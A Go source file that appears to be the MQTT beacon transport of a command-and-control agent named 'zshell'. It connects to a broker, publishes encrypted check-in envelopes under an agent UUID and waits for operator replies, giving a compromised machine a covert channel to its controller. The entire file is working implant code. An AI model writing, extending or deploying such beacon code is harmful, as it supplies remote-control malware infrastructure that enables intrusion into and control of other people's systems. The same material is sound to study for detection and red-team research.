//go:build linux || windows || darwin
// +build linux windows darwin

package main

// MQTT beacon transport: each beacon publishes one encrypted envelope to
// <prefix>/<uuid>/up and waits for the response the server publishes to
// <prefix>/<uuid>/down. The envelope bytes are identical to the TCP/HTTP
// transports, so the server's MQTT listener hands them to the same shared
// envelope handler (ECDH + AEAD + replay checks).

import (
	"fmt"
	"net/url"
	"strings"
	"sync"
	"time"

	mqtt "github.com/eclipse/paho.mqtt.golang"
)

const mqttDefaultPrefix = "zshell"

var (
	mqttMu        sync.Mutex
	mqttClient    mqtt.Client
	mqttClientKey string
	mqttDownCh    chan []byte
	mqttDownTopic string
)

func mqttPrefix() string {
	// Optional override through the same compile-time var family other
	// transports use; default stays stable across server and agent.
	return mqttDefaultPrefix
}

func mqttBeaconTopic(rawURL, hostPort string) (broker, prefix, user, pass string, ok bool) {
	if !strings.Contains(rawURL, "://") {
		rawURL = "mqtt://" + hostPort
	}
	u, err := url.Parse(rawURL)
	if err != nil || u.Host == "" {
		return "", "", "", "", false
	}
	prefix = mqttPrefix()
	broker = "tcp://" + u.Host
	// mqtts:// is not advertised by the server (plain broker only); refuse
	// silently rather than silently downgrading to plaintext.
	if strings.EqualFold(u.Scheme, "mqtts") {
		return "", "", "", "", false
	}
	if u.User != nil {
		user = u.User.Username()
		if p, has := u.User.Password(); has {
			pass = p
		}
	}
	return broker, prefix, user, pass, true
}

// mqttEnsureClient returns a connected client for brokerURL, recreating the
// singleton when the broker endpoint changed. Caller holds mqttMu.
func mqttEnsureClientLocked(brokerURL, user, pass string) (mqtt.Client, error) {
	if mqttClient != nil && mqttClient.IsConnected() && mqttClientKey == brokerURL {
		return mqttClient, nil
	}
	if mqttClient != nil {
		mqttClient.Disconnect(100)
		mqttClient = nil
	}
	down := mqttPrefix() + "/" + agentUUID + "/down"
	opts := mqtt.NewClientOptions().
		AddBroker(brokerURL).
		SetClientID("zshell-agent-" + agentUUID).
		SetCleanSession(true).
		SetAutoReconnect(false).
		SetKeepAlive(30 * time.Second).
		SetConnectTimeout(10 * time.Second).
		SetOrderMatters(false)
	if user != "" {
		opts.SetUsername(user)
		opts.SetPassword(pass)
	}
	ch := make(chan []byte, 4)
	mqttDownCh = ch
	mqttDownTopic = down
	opts.SetDefaultPublishHandler(func(_ mqtt.Client, msg mqtt.Message) {
		if msg.Topic() != mqttDownTopic {
			return
		}
		payload := append([]byte(nil), msg.Payload()...)
		select {
		case mqttDownCh <- payload:
		default:
			// Drop oldest so a stale reply cannot be mistaken for the
			// current request's response.
			select {
			case <-mqttDownCh:
			default:
			}
			select {
			case mqttDownCh <- payload:
			default:
			}
		}
	})
	client := mqtt.NewClient(opts)
	tok := client.Connect()
	if !tok.WaitTimeout(12*time.Second) || tok.Error() != nil {
		err := tok.Error()
		if err == nil {
			err = fmt.Errorf("connect timeout")
		}
		return nil, err
	}
	stok := client.Subscribe(down, 1, nil)
	if !stok.WaitTimeout(10*time.Second) || stok.Error() != nil {
		client.Disconnect(100)
		return nil, fmt.Errorf("subscribe %s: %v", down, stok.Error())
	}
	mqttClient = client
	mqttClientKey = brokerURL
	return client, nil
}

// sendMQTTBeacon performs one request/response exchange over MQTT.
func sendMQTTBeacon(body []byte) []byte {
	return forEachC2Endpoint("mqtt", func(_ int, raw, hostPort, scheme string) []byte {
		return sendMQTTBeaconAt(raw, hostPort, body)
	})
}

func sendMQTTBeaconAt(raw, hostPort string, body []byte) []byte {
	broker, prefix, user, pass, ok := mqttBeaconTopic(raw, hostPort)
	if !ok {
		if Debug {
			fmt.Printf("[!] MQTT beacon: invalid endpoint %q\n", raw)
		}
		return nil
	}
	mqttMu.Lock()
	client, err := mqttEnsureClientLocked(broker, user, pass)
	if err != nil {
		mqttMu.Unlock()
		if Debug {
			fmt.Printf("[!] MQTT beacon connect failed: %v\n", err)
		}
		return nil
	}
	ch := mqttDownCh
	up := prefix + "/" + agentUUID + "/up"
	// Drain any stale reply before publishing the new request.
	for {
		select {
		case <-ch:
		default:
			goto drained
		}
	}
drained:
	tok := client.Publish(up, 1, false, body)
	if !tok.WaitTimeout(10*time.Second) || tok.Error() != nil {
		mqttMu.Unlock()
		if Debug {
			fmt.Printf("[!] MQTT beacon publish failed: %v\n", tok.Error())
		}
		return nil
	}
	mqttMu.Unlock()
	select {
	case resp := <-ch:
		return resp
	case <-time.After(20 * time.Second):
		if Debug {
			fmt.Println("[!] MQTT beacon timed out waiting for down response")
		}
		return nil
	}
}
